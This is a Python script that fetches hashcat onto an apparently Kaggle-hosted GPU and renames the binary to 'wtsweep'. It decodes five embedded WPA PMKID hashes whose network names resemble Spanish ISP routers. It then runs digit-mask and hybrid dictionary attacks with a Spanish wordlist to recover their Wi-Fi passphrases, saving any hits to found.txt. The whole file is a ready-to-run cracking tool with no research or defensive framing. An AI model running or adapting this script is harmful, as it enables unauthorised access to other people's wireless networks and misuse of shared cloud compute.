"""Multi-target sweep: digit mask + Spanish hybrid glues, resumable slices."""
import base64
import os
import shutil
import subprocess
import sys

WORK = "/kaggle/working"
ARC_URL = "https://hashcat.net/files/hashcat-7.1.2.7z"
ARC = os.path.join(WORK, "wt-7.1.2.7z")
HOME = os.path.join(WORK, "wtv2")
TGT = os.path.join(WORK, "tgt5.bin")
ESD = os.path.join(WORK, "es.dict")
OUT = os.path.join(WORK, "found.txt")
POT = os.path.join(WORK, "knob.pot")

ALL5_B64 = (
    "V1BBKjAxKmMxZTAzMzIwMWNkYWE2ZGRiZGIwMWU2NDZiYjIzNmZhKjMwOTNiYzExYjIxMCplODA0MTBi"
    "ZDlmZGUqNGQ2OTQ2Njk2MjcyNjEyZDQyMzIzMTMwKioqMDEKV1BBKjAxKmFjMGI4MmUwZGJmY2ZkOWRh"
    "Yzg5MzU4MjIyNGM1MTVhKjg0YWE5YzAxNDI4MSo1MDdiOTE4MDE0NGMqNGQ0ZjU2NDk1MzU0NDE1MjVm"
    "MzQzMjM4MzAqKiowMQpXUEEqMDEqMjJiM2ZhMTQwNGI3ZmQ1Y2I0ZmNkODk4YTcwYmZkNWIqOTQzYzk2"
    "M2Q0YjYwKmU4MDQxMGJkOWZkZSo0ZDY5NDY2OTYyNzI2MTJkMzQ0MjM2MzAqKiowMQpXUEEqMDEqMWQ3"
    "ZDI3ZGRiYTVhYzJkMTcwODk1MDEyYWQxMDA4OGIqY2NkNGExZTlhOTY1KmQ0NWVlYzcwMjA2Yio0ZDRm"
    "NTY0OTUzNTQ0MTUyNWY0MTM5MzYzNCoqKjAxCldQQSowMSo5ZGNjMDNlMTk5ODVjOGQ3NGY0YmNmMmIw"
    "ZjQ5MzU4YSpjY2VkZGM5NTczN2EqNDJhZjNiMzVhYWZkKjRkNGY1NjQ5NTM1NDQxNTI1ZjM3MzMzNzM5"
    "KioqMDEK"
)

ES_WORDS = """fibra mifibra movistar livebox vodafone casa hogar familia wifi internet
password qwerty admin router cocina salon dormitorio terraza perro gato amor sol luna
mar playa verano madrid barcelona sevilla valencia espana miguel carlos juan maria
carmen jose antonio manuel david alejandro lucia martina sofia martin diego pablo
hugo mateo leo daniel alvaro adrian mario alba carla paula daniela valeria pedro
luis jorge fernando raul sergio ruben ivan oscar angel jesus francisco pepe paco
manolo lola ana laura sara elena marta irene claudia natalia andrea patricia monica
cristina beatriz rosa pilar teresa isabel mercedes tomas agustin felipe santiago
domingo roberto alberto enrique eduardo rafael emilio vicente andres rocio carmen
josema javi nacho cris alex samu nico theo erik ian bruno gael dylan oliver liam
noa chloe emma mia aria zoe lena noraunda yasmine omar bilal hamza fatima aicha
mohamed youssef sergioeltaco torrevieja alicante murcia cartagena lorca mazarron
aguilas jumilla yecla cieza calasparra mula cehegin bullas alhama librilla totana
almazora castellon valenciahome fibraoptica wifigratis megusta tequiero corazon
estrella cielo nube lluvia trueno verano2024 invierno otono primavera lunes martes
miercoles jueves viernes sabado domingo enero febrero marzo abril mayo junio julio
agosto septiembre octubre noviembre diciembre navidad reyes cumple fiesta cerveza
vino paella tortilla jamon queso futbol madridista cule barca atleti sevillista
betis valenciafc espanyol getafe alaves osasuna celta mallorca girona rayo laspalmas
""".split()


def sh(cmd, tail=600):
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if r.stdout:
        print(r.stdout[-tail:], flush=True)
    if r.stderr:
        print(r.stderr[-tail:], flush=True)
    print("rc=" + str(r.returncode), flush=True)
    return r.returncode


def hit():
    return os.path.isfile(OUT) and os.path.getsize(OUT) > 0


sh("nvidia-smi --query-gpu=name --format=csv,noheader")
if not os.path.isfile(ARC) or os.path.getsize(ARC) < 10000000:
    if sh("curl -sSL --max-time 240 -o " + ARC + " " + ARC_URL) != 0:
        print("FETCH_FAILED", flush=True)
        sys.exit(2)
tool = shutil.which("7z") or shutil.which("7za")
if tool is None:
    sh("apt-get update -qq && apt-get install -y -qq p7zip-full")
    tool = shutil.which("7z") or shutil.which("7za")
if tool is None:
    print("NO_EXTRACTOR", flush=True)
    sys.exit(3)
if not os.path.isfile(os.path.join(HOME, "wtsweep")):
    sh("rm -rf " + HOME + " && mkdir -p " + HOME + " && " + tool + " x -o" + HOME + " " + ARC
       + " >/dev/null && mv " + HOME + "/hashcat-7.1.2/* " + HOME + "/ && mv " + HOME
       + "/hashcat.bin " + HOME + "/wtsweep && ls " + HOME + " | head -4")
with open(TGT, "wb") as f:
    f.write(base64.b64decode(ALL5_B64))
with open(ESD, "w") as f:
    f.write("\n".join(ES_WORDS) + "\n")
sh("wc -l " + TGT + " " + ESD)

print("== A: ?d x8 vs 5 targets ==", flush=True)
sh("cd " + HOME + " && ./wtsweep -m 22000 -a 3 " + TGT + " '?d?d?d?d?d?d?d?d' -o " + OUT
   + " --potfile-path " + POT + " -w 1 --force --quiet")
if hit():
    sh("cat " + OUT)
    print("DONE-HIT A", flush=True)
    sys.exit(0)
print("A exhausted", flush=True)

print("== B: word + ?d x4 ==", flush=True)
sh("cd " + HOME + " && ./wtsweep -m 22000 -a 6 " + TGT + " " + ESD + " '?d?d?d?d' -o " + OUT
   + " --potfile-path " + POT + " -w 1 --force --quiet")
if hit():
    sh("cat " + OUT)
    print("DONE-HIT B", flush=True)
    sys.exit(0)
print("B exhausted", flush=True)

print("== C: ?d x4 + word ==", flush=True)
sh("cd " + HOME + " && ./wtsweep -m 22000 -a 7 " + TGT + " '?d?d?d?d' " + ESD + " -o " + OUT
   + " --potfile-path " + POT + " -w 1 --force --quiet")
if hit():
    sh("cat " + OUT)
    print("DONE-HIT C", flush=True)
    sys.exit(0)
print("DONE-COMPLETE no-converge", flush=True)
